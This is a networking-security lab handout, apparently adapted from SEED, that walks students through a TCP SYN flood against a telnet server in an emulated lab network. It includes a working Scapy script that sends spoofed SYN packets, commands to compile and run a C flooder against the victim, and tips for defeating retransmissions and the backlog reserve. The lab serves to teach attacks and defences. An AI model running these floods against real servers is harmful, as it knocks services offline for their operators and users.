In a SYN flood, the attacker sends many SYN packets to a server's TCP port but never finishes the three-way handshake, either by spoofing the source addresses or by not answering. Each SYN fills a slot in the server's queue of half-open connections: SYN received, SYN-ACK sent, no ACK yet. When the queue is full, the server cannot accept new connections. ([SYN flooding and SYN cookies](#concepts-syn-flooding-and-syn-cookies))

The queue's size is a system setting. Note its value. In the `victim` tab, run:

```
root@victim:~# sysctl net.ipv4.tcp_max_syn_backlog
```

`netstat -nat` shows how much of the queue is used. Half-open connections are in state `SYN_RECV`, and completed ones are `ESTABLISHED`.

### Task 1.1: Launching the attack with Python

1. This program sends spoofed SYN packets with random source addresses, ports and sequence numbers. Fill in the missing values (`*`) to aim it at the victim's telnet server, and save it as `~/lab/synflood.py`:

   ```python
   #!/usr/bin/env python3
   from scapy.all import IP, TCP, send
   from ipaddress import IPv4Address
   from random import getrandbits

   ip = IP(dst="*.*.*.*")
   tcp = TCP(dport=**, flags='S')
   pkt = ip/tcp

   while True:
       pkt[IP].src    = str(IPv4Address(getrandbits(32)))  # source IP
       pkt[TCP].sport = getrandbits(16)    # source port
       pkt[TCP].seq   = getrandbits(32)    # sequence number
       send(pkt, verbose = 0)
   ```

2. Clear the victim's TCP cache. When SYN cookies are off, the kernel reserves a quarter of the queue for "proven destinations": hosts that connected to the victim before the attack can still connect during it. In the `victim` tab, show the victim's record of them, then clear it:

   ```
   root@victim:~# ip tcp_metrics show
   root@victim:~# ip tcp_metrics flush
   ```

3. Run your program as root, in the `seed@VM` tab: `sudo python3 ~/lab/synflood.py`.
4. Let it run for at least a minute. Then, in the `user1` tab, try to telnet to the victim: `telnet 10.9.0.5`.

Your attack will very likely fail at first. Apart from the TCP cache, these are the usual reasons, and what to do about them:

- **Retransmissions.** The victim resends each SYN-ACK several times (`sysctl net.ipv4.tcp_synack_retries`, 5 by default), then frees the slot. Your program and the real telnet SYN race for each freed slot, and Python may be too slow to win. Run several copies of your program at once.

- **The queue's size.** A smaller queue is easier to fill. On the victim, try `sysctl -w net.ipv4.tcp_max_syn_backlog=80`; a quarter is reserved, so about 60 slots are left. While the attack runs, count the half-open connections:

  ```
  root@victim:~# netstat -tna | grep SYN_RECV | wc -l
  root@victim:~# ss -n state syn-recv sport = :23 | wc -l
  ```

  On this kernel `ss` prints a harmless `RTNETLINK answers: Invalid argument` before its count; `netstat` does not.

> **Note:** this machine is emulated, so Python sends packets more slowly here than on SEED's virtual machine, and you may need more copies of your program running at once.

> **Questions:** How many copies of your program do you need for a reasonable success rate? While the attack runs, how many half-open connections do you count, and how does that compare with the queue's size?

### Task 1.2: Launching the attack with C

If you can send spoofed SYN packets fast enough, every problem above goes away except the TCP cache. `~/lab/volumes/synflood.c` is SEED's C version.

1. Restore the queue's size to its first value, the one you noted at the start, and clear the TCP cache again.
2. In the `seed@VM` tab, compile the program and attack the victim with it:

   ```
   $ cd ~/lab/volumes
   $ gcc -o synflood synflood.c
   $ sudo ./synflood 10.9.0.5 23
   ```

3. Try to telnet to the victim from `user1` again.

> **Questions:** How does the result compare with the Python version's? What explains the difference?

> **Differs from SEED:** SEED's Task 1.3 (SYN cookies) is left out, because this kernel is built without them.

> **Check:** the Check counts the half-open connections on the victim's telnet port. It passes while there are at least 20, so press it while your attack is running.
